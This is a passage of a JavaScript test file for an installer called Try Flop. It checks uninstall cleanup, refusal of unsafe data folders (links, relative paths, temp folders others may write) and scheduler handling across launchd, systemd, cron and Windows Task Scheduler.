  assert.equal(dataFolderProblem({}), null, 'the person\'s own install');
  const proof = join(h, '.tryflop-proof');
  assert.equal(dataFolderProblem({ FLOP_MCP_HOME: join(proof, 'home'), FLOP_MCP_PAYERS: join(proof, 'payers'), FLOP_MCP_HUMAN_DIR: join(proof, 'TryFlop'), FLOP_MCP_APP_ROOT: join(proof, 'app') }), null, 'the proof\'s layout');
  // Uninstall: a code folder beside the person's own things keeps them; only Try Flop's entries go.
  const { io, base } = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[1] === 'get' ? 1 : 0, stdout: '', stderr: '' }) });
  fakeCopy(join(base, 'app'));
  mkdirSync(join(base, 'app', 'notes'), { recursive: true }); // not Try Flop's
  mkdirSync(join(base, 'bin'), { recursive: true });
  writeFileSync(join(base, 'bin', 'tryflop'), '#!/bin/sh\n');
  writeFileSync(join(base, 'bin', 'other-tool'), '#!/bin/sh\n');
  mkdirSync(join(base, 'logs'), { recursive: true });
  writeFileSync(join(base, 'logs', 'scheduler.log'), 'x');
  writeFileSync(join(base, 'logs', 'silent-days-devnet.json'), '{}');
  writeFileSync(join(base, 'logs', 'tryflop-task-ab12cd34.xml'), 'x');
  writeFileSync(join(base, 'logs', 'mine.log'), 'x');
  await runUninstall([], io);
  assert.ok(!existsSync(join(base, 'app', '0.1.0')), 'the code copy goes');
  assert.ok(existsSync(join(base, 'app', 'notes')), 'what is not Try Flop\'s stays');
  assert.ok(!existsSync(join(base, 'bin', 'tryflop')) && existsSync(join(base, 'bin', 'other-tool')));
  assert.deepEqual(readdirSync(join(base, 'logs')), ['mine.log']);
  // With nothing else there, the folders themselves go.
  const clean = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[1] === 'get' ? 1 : 0, stdout: '', stderr: '' }) });
  fakeCopy(join(clean.base, 'app'));
  mkdirSync(join(clean.base, 'bin'), { recursive: true });
  writeFileSync(join(clean.base, 'bin', 'tryflop'), '#!/bin/sh\n');
  await runUninstall([], clean.io);
  assert.ok(!existsSync(join(clean.base, 'app')) && !existsSync(join(clean.base, 'bin')) && !existsSync(join(clean.base, 'logs')));
  assert.match(clean.out.join(''), /The copied code \(.*\) is removed\./);
});

test('push-gate review of a4bea37: the data folders follow an allow rule (all four side by side in a folder of their own, no links), compared through links', async () => {
  const { homedir } = await import('node:os');
  const { symlinkSync } = await import('node:fs');
  const four = (/** @type {string} */ parent, names = ['home', 'payers', 'TryFlop', 'app']) => ({ FLOP_MCP_HOME: join(parent, names[0]), FLOP_MCP_PAYERS: join(parent, names[1]), FLOP_MCP_HUMAN_DIR: join(parent, names[2]), FLOP_MCP_APP_ROOT: join(parent, names[3]) });
  const fresh = () => mkdtempSync(join(tmpdir(), 'tryflop-folders-'));
  assert.equal(dataFolderProblem(four(fresh())), null);
  // Exactly home, payers, TryFlop and app (push-gate review of 4ac7d10: a free name let a data folder be
  // ~/Library/LaunchAgents or ~/.nvm/versions; two names in different Unicode forms are one folder on a Mac).
  for (const names of [['home', 'payers', 'bin', 'app'], ['home', 'payers', 'home', 'app'], ['LaunchAgents', 'payers', 'TryFlop', 'app'], ['home', 'payers', 'TryFlop', 'appé']]) {
    assert.match(String(dataFolderProblem(four(fresh(), names))), /Nothing was changed\.$/, names.join(','));
  }
  // <dir> directly inside the home or temp folder: never nested in another install's data folder.
  const proofLike = fresh();
  assert.match(String(dataFolderProblem(four(join(proofLike, 'home', 'x')))), /is not directly inside either/);
  assert.equal(dataFolderProblem(four(join(homedir(), 'Library'))), null, '~/Library/{home,payers,TryFlop}: three new subfolders, none of which runs anything');
  // Relative paths name somewhere else once the scheduler starts in another folder.
  assert.match(String(dataFolderProblem({ FLOP_MCP_HOME: 'p/home', FLOP_MCP_PAYERS: 'p/payers', FLOP_MCP_HUMAN_DIR: 'p/TryFlop', FLOP_MCP_APP_ROOT: 'p/app' })), /relative path/);
  // A folder that is a link could lead the sandbox anywhere (the sandbox grants real paths): refused.
  const linked = fresh();
  symlinkSync(join(linked, 'elsewhere'), join(linked, 'TryFlop'));
  assert.match(String(dataFolderProblem(four(linked))), /TryFlop is a link/);
  // A folder of their own that is a link to the home folder IS the home folder: compared as the file system sees it.
  const viaLink = join(tmpdir(), `tryflop-via-${process.pid}-${Date.now()}`);
  symlinkSync(homedir(), viaLink);
  try {
    assert.match(String(dataFolderProblem(four(viaLink))), /tryflop-via-.* is a link/, '<dir> itself may not be a link (push-gate review of 2875307)');
  } finally {
    rmSync(viaLink, { force: true });
  }
});

test('push-gate review of a4bea37: "can\'t tell" is never "removed"; a timer or task switched off by hand is set up again; launchd outside a desktop login is left alone', () => {
  // launchd: bootout fails and print gives no answer (a timeout): reported, the first time and the second (no file left).
  const mac = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'bootout' ? { status: 5, stdout: '', stderr: 'Boot-out failed: 5' } : cmd === '/bin/launchctl' && args[0] === 'print' ? { status: null, stdout: '', stderr: '', error: 'spawnSync /bin/launchctl ETIMEDOUT' } : { status: 0, stdout: '', stderr: '' }) });
  const own = { ...mac.io, env: {} };
  const plist = join(mac.io.home, 'Library', 'LaunchAgents', 'com.tryflop.daily.plist');
  mkdirSync(dirname(plist), { recursive: true });
  writeFileSync(plist, '<plist/>');
  assert.equal(removeScheduler(own, 'testnet', null).length, 1);
  assert.ok(!existsSync(plist));
  assert.equal(removeScheduler(own, 'testnet', null).length, 1, 'still "can\'t tell" without the file: still reported');
  // systemd: the timer runs but was disabled by hand (`disable` without --now: it would not start after a reboot).
  let enabled = true;
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => {
    if (cmd === 'systemctl' && args.includes('enable')) enabled = true;
    if (cmd === 'systemctl' && args.includes('is-enabled')) return { status: enabled ? 0 : 1, stdout: enabled ? 'enabled\n' : 'disabled\n', stderr: '' };
    return { status: 0, stdout: cmd === 'loginctl' ? 'Linger=yes\n' : '', stderr: '' };
  } });
  const lo = { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(linux.base, 'logs') };
  const lio = { ...linux.io, env: { XDG_RUNTIME_DIR: join(linux.base, 'run') } };
  assert.equal(installScheduler(lio, lo).ok, true);
  const kept = installScheduler(lio, lo);
  assert.ok(kept.ok && kept.unchanged);
  enabled = false;
  const re = installScheduler(lio, lo);
  assert.ok(re.ok && !re.unchanged, 'disabled by hand: enabled again');
  assert.equal(enabled, true);
  // Windows: the task is there (/Query 0) but disabled: its XML says so under <Settings>.
  let disabled = false;
  const win = fakeIo({ io: { platform: 'win32', env: {} }, answers: (cmd, args) => {
    if (args[0] === '/Create') disabled = false;
    if (args[0] === '/Query' && args.includes('/XML')) return { status: 0, stdout: `<Task><Triggers><CalendarTrigger><Enabled>true</Enabled></CalendarTrigger></Triggers><Settings><Enabled>${disabled ? 'false' : 'true'}</Enabled></Settings></Task>`, stderr: '' };
    return { status: 0, stdout: '', stderr: '' };
  } });
  const wo = { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(win.base, 'logs') };
  assert.equal(installScheduler(win.io, wo).ok, true);
  const same = installScheduler(win.io, wo);
  assert.ok(same.ok && same.unchanged);
  disabled = true;
  const again = installScheduler(win.io, wo);
  assert.ok(again.ok && !again.unchanged, 'disabled by hand: created again');
  assert.equal(disabled, false);
  // launchd over SSH with nobody logged in at the screen: no gui domain to ask, so an identical plist is left alone.
  const ssh = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'print' ? { status: 113, stdout: '', stderr: 'Could not find domain' } : { status: 0, stdout: '', stderr: '' }) });
  const so = { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(ssh.base, 'logs') };
  const sio = { ...ssh.io, env: {} };
  const first = schedulerPlan({ platform: 'darwin', uid: 501, home: sio.home, nodePath: sio.execPath, binPath: '/b', network: 'testnet', hour: 1, minute: 2, suffix: '', env: {}, logDir: join(ssh.base, 'logs') });
  mkdirSync(dirname(first.files[0].path), { recursive: true });
  writeFileSync(first.files[0].path, first.files[0].content);
  const left = installScheduler(sio, so);
  assert.ok(left.ok && left.unchanged, 'unknown is not "not held"');
  assert.ok(!ssh.calls.some((c) => c.args[0] === 'bootout' || c.args[0] === 'bootstrap'));
});

test('push-gate review of 4ac7d10: plain setup never re-enables a job switched off by hand, changes nothing when the scheduler cannot say, and finds no job on cron-only Linux', async () => {
  // Linux with systemd: setup --daily on, then the person runs `systemctl --user disable` on the timer.
  let enabled = false;
  const { io, calls, out, base } = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => {
    if (cmd === 'claude') return { status: 1, stdout: '', stderr: '' };
    if (cmd === 'loginctl') return { status: 0, stdout: 'Linger=yes\n', stderr: '' };
    if (cmd === 'systemctl' && args.includes('enable')) enabled = true;
    if (cmd === 'systemctl' && args.includes('disable')) enabled = false;
    if (cmd === 'systemctl' && args.includes('is-enabled')) return { status: enabled ? 0 : 1, stdout: enabled ? 'enabled\n' : 'disabled\n', stderr: '' };
    if (cmd === 'systemctl' && args.includes('is-active')) return { status: 0, stdout: '', stderr: '' };
    return { status: 0, stdout: '', stderr: '' };
  } });
  mkdirSync(join(base, 'run', 'systemd'), { recursive: true });
  const lio = { ...io, env: { ...io.env, XDG_RUNTIME_DIR: join(base, 'run') } };
  assert.equal(await mainOuter(['setup', '--daily', 'on'], lio), 0);
  assert.match(out.join(''), /Daily run: on \(systemd\)/);
  const settingsFile = join(base, 'home', 'testnet', 'wallet', 'settings.json');
  enabled = false; // switched off by hand
  const before = calls.length;
  out.length = 0;
  await mainOuter(['setup'], lio);
  assert.match(out.join(''), /switched off by hand, so it is removed and off now/);
  assert.match(out.join(''), /May Try Flop run once a day/);
  assert.ok(!calls.slice(before).some((c) => c.args.includes('enable')), 'never re-enabled by a plain setup');
  assert.equal(readAgentSettings(settingsFile)?.daily, 'off');
  // macOS: settings say on, no plist, and launchd gives no answer (a timeout): nothing changes, and it says so.
  const mac = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'print' ? { status: null, stdout: '', stderr: '', error: 'ETIMEDOUT' } : { status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  const macSettings = join(mac.base, 'home', 'testnet', 'wallet', 'settings.json');
  mkdirSync(dirname(macSettings), { recursive: true });
  writeFileSync(macSettings, JSON.stringify({ ...newAgentSettings({ now: () => 0 }), daily: 'on', scheduler: 'launchd' }), { mode: 0o600 });
  await mainOuter(['setup'], mac.io);
  assert.match(mac.out.join(''), /could not say whether its job is there right now, so nothing was changed/);
  assert.equal(readAgentSettings(macSettings)?.daily, 'on');
  assert.ok(!mac.calls.some((c) => c.args[0] === 'bootstrap' || c.args[0] === 'bootout'));
  // Cron-only Linux (no systemctl at all): no job is "can't tell", it is gone.
  const cronOnly = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'systemctl' ? { status: null, stdout: '', stderr: '', error: 'spawnSync systemctl ENOENT' } : cmd === 'crontab' ? { status: 1, stdout: '', stderr: 'no crontab for u' } : { status: 0, stdout: '', stderr: '' }) });
  assert.equal(jobState({ ...cronOnly.io, env: { XDG_RUNTIME_DIR: join(cronOnly.base, 'none') } }, 'testnet', null), 'gone');
});

test('security review of 2875307: a data folder in the shared temp folder must exist already, belong to this user and be writable by nobody else', async () => {
  const { chmodSync } = await import('node:fs');
  const four = (/** @type {string} */ parent) => ({ FLOP_MCP_HOME: join(parent, 'home'), FLOP_MCP_PAYERS: join(parent, 'payers'), FLOP_MCP_HUMAN_DIR: join(parent, 'TryFlop'), FLOP_MCP_APP_ROOT: join(parent, 'app') });
  // Not there yet: on Linux anyone could create it in /tmp first.
  assert.match(String(dataFolderProblem(four(join(tmpdir(), `tryflop-absent-${process.pid}-${Date.now()}`)))), /must already exist in the temp folder/);
  // Others may write it, or a folder inside it: refused.
  const open = mkdtempSync(join(tmpdir(), 'tryflop-open-'));
  chmodSync(open, 0o777);
  assert.match(String(dataFolderProblem(four(open))), /others may write it/);
  const inner = mkdtempSync(join(tmpdir(), 'tryflop-inner-'));
  mkdirSync(join(inner, 'app'), { mode: 0o700 });
  chmodSync(join(inner, 'app'), 0o757);
  assert.match(String(dataFolderProblem(four(inner))), /app belongs to another user or others may write it/, 'write by others: always refused');
  // Group write: fine only for a private group numbered like the user (Linux's umask 002); a Mac's staff group (20) is
  // everyone's (push-gate review of b96ca53: the test must hold on both).
  chmodSync(join(inner, 'app'), 0o775);
  const privateGroup = typeof process.getgid === 'function' && process.getgid() === process.getuid() && statSync(join(inner, 'app')).gid === process.getgid();
  if (privateGroup) assert.equal(dataFolderProblem(four(inner)), null, 'group of one: accepted');
  else assert.match(String(dataFolderProblem(four(inner))), /app belongs to another user or others may write it/, 'a shared group: refused');
  // A temp folder others may write without the sticky bit lets them swap <dir>: refused (os.tmpdir() reads TMPDIR).
  const loose = mkdtempSync(join(tmpdir(), 'tryflop-loose-'));
  chmodSync(loose, 0o777);
  const savedTmp = process.env.TMPDIR;
  process.env.TMPDIR = loose;
  try {
    assert.match(String(dataFolderProblem(four(mkdtempSync(join(loose, 'p-'))))), /lets others swap folders in it/);
    chmodSync(loose, 0o1777);
    assert.equal(dataFolderProblem(four(mkdtempSync(join(loose, 'q-')))), null, 'sticky, like /tmp: fine');
  } finally {
    if (savedTmp === undefined) delete process.env.TMPDIR; else process.env.TMPDIR = savedTmp;
  }
  // Made privately (mkdtemp, 0700): fine.
  assert.equal(dataFolderProblem(four(mkdtempSync(join(tmpdir(), 'tryflop-private-')))), null);
});

test('push-gate review of 2875307: <dir> may not be a link; "can\'t tell" from cron, is-enabled or a Mac without a desktop login changes nothing', () => {
  // A crontab that does not answer (a timeout) is "can't tell"; one that refuses this user (cron.allow) means no job.
  const slow = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: null, stdout: '', stderr: '', error: 'spawnSync crontab ETIMEDOUT' } : { status: null, stdout: '', stderr: '', error: 'spawnSync systemctl ENOENT' }) });
  assert.equal(jobState({ ...slow.io, env: { XDG_RUNTIME_DIR: join(slow.base, 'none') } }, 'testnet', null), 'unknown');
  const refused = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: 1, stdout: '', stderr: 'You (u) are not allowed to use this program (crontab)' } : { status: null, stdout: '', stderr: '', error: 'spawnSync systemctl ENOENT' }) });
  assert.equal(jobState({ ...refused.io, env: { XDG_RUNTIME_DIR: join(refused.base, 'none') } }, 'testnet', null), 'gone');
  // systemd: is-enabled gives no answer (no bus): never read as "not switched off".
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' && args.includes('is-enabled') ? { status: 1, stdout: '', stderr: 'Failed to connect to bus' } : cmd === 'systemctl' ? { status: 0, stdout: '', stderr: '' } : { status: 1, stdout: '', stderr: 'no crontab for u' }) });
  mkdirSync(join(linux.base, 'run', 'systemd'), { recursive: true });
  const timer = join(linux.io.home, '.config', 'systemd', 'user', 'tryflop-daily.timer');
  mkdirSync(dirname(timer), { recursive: true });
  writeFileSync(timer, '[Timer]');
  assert.equal(jobState({ ...linux.io, env: { XDG_RUNTIME_DIR: join(linux.base, 'run') } }, 'testnet', null), 'unknown');
  // A Mac reached over SSH with nobody at the screen: an older plist is not re-pointed (that would fail and switch it off).
  const ssh = fakeIo({ answers: (cmd, args) => (cmd === '/bin/launchctl' && args[0] === 'print' ? { status: 113, stdout: '', stderr: 'Could not find domain' } : { status: 0, stdout: '', stderr: '' }) });
  const plist = join(ssh.io.home, 'Library', 'LaunchAgents', 'com.tryflop.daily.plist');
  mkdirSync(dirname(plist), { recursive: true });
  writeFileSync(plist, '<plist/>');
  assert.equal(jobState({ ...ssh.io, env: {} }, 'testnet', null), 'unknown');
});

test('push-gate review of b96ca53: a running timer whose file was deleted by hand is "switched off"; a crontab that does not answer is never "removed"', () => {
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' && args.includes('is-active') ? { status: 0, stdout: '', stderr: '' } : cmd === 'systemctl' && args.includes('is-enabled') ? { status: 1, stdout: '', stderr: 'Failed to get unit file state for tryflop-daily.timer: No such file or directory' } : cmd === 'crontab' ? { status: 1, stdout: '', stderr: 'no crontab for u' } : { status: 0, stdout: '', stderr: '' }) });
  mkdirSync(join(linux.base, 'run', 'systemd'), { recursive: true });
  assert.equal(jobState({ ...linux.io, env: { XDG_RUNTIME_DIR: join(linux.base, 'run') } }, 'testnet', null), 'off');
  const slow = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: null, stdout: '', stderr: '', error: 'spawnSync crontab ETIMEDOUT' } : { status: null, stdout: '', stderr: '', error: 'spawnSync systemctl ENOENT' }) });
  const problems = removeScheduler({ ...slow.io, env: { XDG_RUNTIME_DIR: join(slow.base, 'none') } }, 'testnet', null);
  assert.equal(problems.length, 1);
  assert.match(problems[0], /crontab -l did not answer/);
});

test('push-gate review of 3ff0c9f: a crontab this user may not run is no job (only a timeout is "can\'t tell"); removing a running timer whose file was deleted stops it', () => {
  const locked = fakeIo({ io: { platform: 'linux' }, answers: (cmd) => (cmd === 'crontab' ? { status: null, stdout: '', stderr: '', error: 'spawnSync crontab EACCES' } : { status: null, stdout: '', stderr: '', error: 'spawnSync systemctl ENOENT' }) });
  const own = { ...locked.io, env: { XDG_RUNTIME_DIR: join(locked.base, 'none') } };
  assert.equal(jobState(own, 'testnet', null), 'gone');
  assert.deepEqual(removeScheduler(own, 'testnet', null), [], 'never "could NOT be fully removed" on every run');
  // The timer runs, its file was deleted by hand: stop reaches it, disable answers 1, is-active then says inactive.
  let active = true;
  const linux = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => {
    if (cmd === 'systemctl' && args.includes('stop')) { active = false; return { status: 0, stdout: '', stderr: '' }; }
    if (cmd === 'systemctl' && args.includes('disable')) return { status: 1, stdout: '', stderr: 'Unit file tryflop-daily.timer does not exist.' };
    if (cmd === 'systemctl' && args.includes('is-active')) return { status: active ? 0 : 3, stdout: '', stderr: '' };
    return { status: cmd === 'crontab' ? 1 : 0, stdout: '', stderr: cmd === 'crontab' ? 'no crontab for u' : '' };
  } });
  mkdirSync(join(linux.base, 'run', 'systemd'), { recursive: true });
  const lio = { ...linux.io, env: { XDG_RUNTIME_DIR: join(linux.base, 'run') } };
  assert.equal(jobState(lio, 'testnet', null), 'off');
  assert.deepEqual(removeScheduler(lio, 'testnet', null), []);
  assert.equal(active, false, 'the loaded timer was stopped');
});

test('review of c8a13bb: the tool check compares the whole Args line (a space in a path, another network); the printed command works in Git Bash on Windows', () => {
  const env = { FLOP_MCP_HOME: '/p q/data' };
  const text = (args, extra = '') => `x:\n  Command: /n/node\n  Args: ${args}\n${extra}`;
  assert.equal(sameTool(text('/opt/Try Flop/app/bin/tryflop.mjs serve --network testnet', '  Environment:\n    FLOP_MCP_HOME=/p q/data\n'), '/n/node', '/opt/Try Flop/app/bin/tryflop.mjs serve --network testnet', env), true, 'a space in the path');
  assert.equal(sameTool(text('/b/tryflop.mjs serve --network devnet', '  Environment:\n    FLOP_MCP_HOME=/p q/data\n'), '/n/node', '/b/tryflop.mjs serve --network testnet', env), false, 'the other network');
  assert.equal(sameTool(text('/b/tryflop.mjs serve --network testnet'), '/n/node', '/b/tryflop.mjs serve --network testnet', {}), true, 'a default install: no Environment section');
  // Windows, Claude Code not startable from here: the command to paste uses forward slashes and quotes the spaces.
  const win = fakeIo({ io: { platform: 'win32', execPath: 'C:\\Program Files\\nodejs\\node.exe', env: {} }, answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) }).io;
  const lines = registerClaude(win, 'C:\\Users\\u\\.tryflop\\app\\0.1.0\\node_modules\\tryflop\\bin\\tryflop.mjs', 'testnet');
  assert.match(lines[1], /^ {2}claude mcp add --scope user tryflop -- "C:\/Program Files\/nodejs\/node\.exe" C:\/Users\/u\/\.tryflop\/app\/0\.1\.0\/node_modules\/tryflop\/bin\/tryflop\.mjs serve --network testnet$/);
  assert.ok(!lines[1].includes('\\'), 'no backslash for Git Bash to swallow');
});

test('merge review of 2e091f3: the fingerprint ignores file times and listing order and covers e2e/; uninstall removes fingerprinted copies and leftovers', async () => {
  const { utimesSync } = await import('node:fs');
  const root = mkdtempSync(join(tmpdir(), 'tryflop-fp-'));
  const app = join(root, 'pkg');
  for (const [rel, text] of [['package.json', '{"name":"tryflop","version":"0.1.0"}'], ['bin/tryflop.mjs', 'x'], ['src/a.js', 'a'], ['src/b.js', 'b'], ['e2e/sandbox-smoke.mjs', 's']]) {
    mkdirSync(dirname(join(app, rel)), { recursive: true });
    writeFileSync(join(app, rel), text);
  }
  const first = packageFingerprint(app);
  utimesSync(join(app, 'src', 'a.js'), new Date(2020, 0, 1), new Date(2020, 0, 1));
  assert.equal(packageFingerprint(app), first, 'file times do not count');
  writeFileSync(join(app, 'e2e', 'sandbox-smoke.mjs'), 's2');
  assert.notEqual(packageFingerprint(app), first, 'the shipped smoke test counts');
  // Uninstall: a <version>-<fingerprint> copy, an old <version> copy and a half-made .tmp-<pid> all go; nothing else does.
  const { io, base } = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[1] === 'get' ? 1 : 0, stdout: '', stderr: '' }) });
  fakeCopy(join(base, 'app'), `0.1.0-${first}`);
  fakeCopy(join(base, 'app'), '0.1.0');
  mkdirSync(join(base, 'app', `0.1.0-${first}.tmp-4242`), { recursive: true });
  await runUninstall([], io);
  assert.ok(!existsSync(join(base, 'app')), 'every copy and leftover removed, then the empty folder');
});
